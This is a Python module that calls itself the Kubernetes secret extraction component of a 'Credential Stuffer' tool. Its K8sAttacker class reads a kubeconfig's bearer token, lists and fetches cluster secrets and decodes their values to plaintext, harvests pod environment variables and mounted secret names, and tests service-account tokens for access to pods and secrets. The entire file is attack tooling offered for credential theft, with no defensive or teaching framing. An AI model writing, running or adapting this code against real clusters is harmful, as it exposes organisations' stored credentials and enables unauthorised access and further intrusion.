#!/usr/bin/env python3
"""
Kubernetes Secret Extraction Module for Ssophiz Credential Stuffer v5.0
=======================================================================
Extract secrets from Kubernetes clusters

Usage:
    from k8s_attacks import K8sAttacker
    attacker = K8sAttacker(kubeconfig='~/.kube/config')
    secrets = attacker.list_secrets(namespace='default')
"""

import json
import base64
import os
from typing import Dict, List, Optional
from pathlib import Path


class K8sAttacker:
    """Kubernetes secret extraction toolkit"""
    
    def __init__(self, kubeconfig: str = None, timeout: int = 10):
        self.timeout = timeout
        self.kubeconfig = kubeconfig or os.path.expanduser('~/.kube/config')
        self.api_url = None
        self.token = None
        self.ca_cert = None
        
        # Try to load kubeconfig
        self._load_kubeconfig()
    
    def _load_kubeconfig(self):
        """Load Kubernetes kubeconfig file"""
        try:
            # Simplified kubeconfig parsing
            # Would use kubernetes client library in production
            if os.path.exists(self.kubeconfig):
                with open(self.kubeconfig, 'r') as f:
                    import yaml
                    config = yaml.safe_load(f)
                
                # Extract current context
                current_context = config.get('current-context')
                contexts = config.get('contexts', [])
                context = next((c['context'] for c in contexts if c['name'] == current_context), None)
                
                if context:
                    self.api_url = context.get('cluster')
                    
                    # Get cluster info
                    clusters = config.get('clusters', [])
                    cluster_info = next((c['cluster'] for c in clusters if c['name'] == self.api_url), {})
                    self.api_server = cluster_info.get('server')
                    self.ca_cert = cluster_info.get('certificate-authority')
                    
                    # Get user info
                    users = config.get('users', [])
                    user_info = next((u['user'] for u in users if u['name'] == context.get('user')), {})
                    self.token = user_info.get('token')
                    self.client_key = user_info.get('client-key')
                    self.client_cert = user_info.get('client-certificate')
                    
        except Exception as e:
            print(f"Warning: Could not load kubeconfig: {e}")
    
    def list_secrets(self, namespace: str = 'default') -> Dict:
        """
        List all secrets in a namespace
        
        Args:
            namespace: Kubernetes namespace
            
        Returns:
            Dict with secrets list
        """
        result = {
            'namespace': namespace,
            'secrets': [],
            'total': 0,
            'errors': []
        }
        
        try:
            import requests
            
            url = f"{self.api_server}/api/v1/namespaces/{namespace}/secrets"
            headers = {
                'Authorization': f'Bearer {self.token}',
                'Content-Type': 'application/json'
            }
            
            response = requests.get(
                url,
                headers=headers,
                timeout=self.timeout,
                verify=self.ca_cert if self.ca_cert else True
            )
            
            if response.status_code == 200:
                data = response.json()
                result['total'] = len(data.get('items', []))
                
                for secret in data.get('items', []):
                    secret_info = {
                        'name': secret.get('metadata', {}).get('name'),
                        'type': secret.get('type'),
                        'created': secret.get('metadata', {}).get('creationTimestamp'),
                        'data_keys': list(secret.get('data', {}).keys()),
                    }
                    result['secrets'].append(secret_info)
            else:
                result['errors'].append(f"Failed to list secrets: {response.status_code}")
                
        except Exception as e:
            result['errors'].append(str(e))
        
        return result
    
    def get_secret(self, name: str, namespace: str = 'default') -> Dict:
        """
        Get specific secret and decode data
        
        Args:
            name: Secret name
            namespace: Kubernetes namespace
            
        Returns:
            Dict with secret data
        """
        result = {
            'name': name,
            'namespace': namespace,
            'type': None,
            'data': {},
            'decoded_data': {},
            'errors': []
        }
        
        try:
            import requests
            
            url = f"{self.api_server}/api/v1/namespaces/{namespace}/secrets/{name}"
            headers = {
                'Authorization': f'Bearer {self.token}',
                'Content-Type': 'application/json'
            }
            
            response = requests.get(
                url,
                headers=headers,
                timeout=self.timeout,
                verify=self.ca_cert if self.ca_cert else True
            )
            
            if response.status_code == 200:
                secret = response.json()
                result['type'] = secret.get('type')
                result['data'] = secret.get('data', {})
                
                # Decode base64 data
                for key, value in secret.get('data', {}).items():
                    try:
                        decoded = base64.b64decode(value).decode('utf-8')
                        result['decoded_data'][key] = decoded
                    except:
                        result['decoded_data'][key] = value  # Keep original if decode fails
            else:
                result['errors'].append(f"Failed to get secret: {response.status_code}")
                
        except Exception as e:
            result['errors'].append(str(e))
        
        return result
    
    def extract_pod_env(self, pod_name: str, namespace: str = 'default') -> Dict:
        """
        Extract environment variables from a pod
        
        Args:
            pod_name: Pod name
            namespace: Kubernetes namespace
            
        Returns:
            Dict with pod environment variables
        """
        result = {
            'pod': pod_name,
            'namespace': namespace,
            'env_vars': {},
            'secrets_mounted': [],
            'configmaps_mounted': [],
            'errors': []
        }
        
        try:
            import requests
            
            # Get pod details
            url = f"{self.api_server}/api/v1/namespaces/{namespace}/pods/{pod_name}"
            headers = {
                'Authorization': f'Bearer {self.token}',
                'Content-Type': 'application/json'
            }
            
            response = requests.get(
                url,
                headers=headers,
                timeout=self.timeout,
                verify=self.ca_cert if self.ca_cert else True
            )
            
            if response.status_code == 200:
                pod = response.json()
                
                # Extract environment variables
                for container in pod.get('spec', {}).get('containers', []):
                    container_name = container.get('name')
                    env = container.get('env', [])
                    
                    for env_var in env:
                        var_name = env_var.get('name')
                        
                        # Direct value
                        if 'value' in env_var:
                            result['env_vars'][var_name] = env_var['value']
                        
                        # From secret
                        elif 'valueFrom' in env_var:
                            ref = env_var['valueFrom']
                            if 'secretKeyRef' in ref:
                                secret_name = ref['secretKeyRef']['name']
                                secret_key = ref['secretKeyRef']['key']
                                result['env_vars'][var_name] = f"<secret:{secret_name}/{secret_key}>"
                                if secret_name not in result['secrets_mounted']:
                                    result['secrets_mounted'].append(secret_name)
                            
                            if 'configMapKeyRef' in ref:
                                cm_name = ref['configMapKeyRef']['name']
                                result['env_vars'][var_name] = f"<configmap:{cm_name}>"
                                if cm_name not in result['configmaps_mounted']:
                                    result['configmaps_mounted'].append(cm_name)
                
                # Check mounted volumes
                for volume in pod.get('spec', {}).get('volumes', []):
                    if 'secret' in volume:
                        secret_name = volume['secret']['secretName']
                        if secret_name not in result['secrets_mounted']:
                            result['secrets_mounted'].append(secret_name)
                    
                    if 'configMap' in volume:
                        cm_name = volume['configMap']['name']
                        if cm_name not in result['configmaps_mounted']:
                            result['configmaps_mounted'].append(cm_name)
            else:
                result['errors'].append(f"Failed to get pod: {response.status_code}")
                
        except Exception as e:
            result['errors'].append(str(e))
        
        return result
    
    def validate_sa_token(self, token: str, namespace: str = 'default') -> Dict:
        """
        Validate service account token
        
        Args:
            token: Service account token
            namespace: Kubernetes namespace
            
        Returns:
            Dict with validation results
        """
        result = {
            'valid': False,
            'service_account': None,
            'namespace': None,
            'permissions': [],
            'errors': []
        }
        
        try:
            import requests
            import jwt
            
            # Decode JWT token
            try:
                decoded = jwt.decode(token, options={"verify_signature": False})
                result['service_account'] = decoded.get('kubernetes.io/serviceaccount/service-account-name')
                result['namespace'] = decoded.get('kubernetes.io/serviceaccount/namespace')
                result['uid'] = decoded.get('kubernetes.io/serviceaccount/service-account.uid')
            except:
                pass
            
            # Test token by accessing API
            headers = {
                'Authorization': f'Bearer {token}',
                'Content-Type': 'application/json'
            }
            
            # Try to list pods in namespace
            url = f"{self.api_server}/api/v1/namespaces/{namespace}/pods"
            response = requests.get(url, headers=headers, timeout=self.timeout)
            
            if response.status_code in [200, 403]:
                result['valid'] = True
                if response.status_code == 200:
                    result['permissions'].append('list:pods')
            
            # Try to list secrets
            url = f"{self.api_server}/api/v1/namespaces/{namespace}/secrets"
            response = requests.get(url, headers=headers, timeout=self.timeout)
            
            if response.status_code in [200, 403]:
                if response.status_code == 200:
                    result['permissions'].append('list:secrets')
                    
        except Exception as e:
            result['errors'].append(str(e))
        
        return result


# Example usage
if __name__ == '__main__':
    attacker = K8sAttacker()
    
    # List secrets in default namespace
    print("Listing secrets in default namespace...")
    secrets = attacker.list_secrets('default')
    print(f"Found {secrets['total']} secrets")
    
    for secret in secrets['secrets'][:5]:
        print(f"  - {secret['name']} ({secret['type']})")
        print(f"    Keys: {', '.join(secret['data_keys'][:3])}")
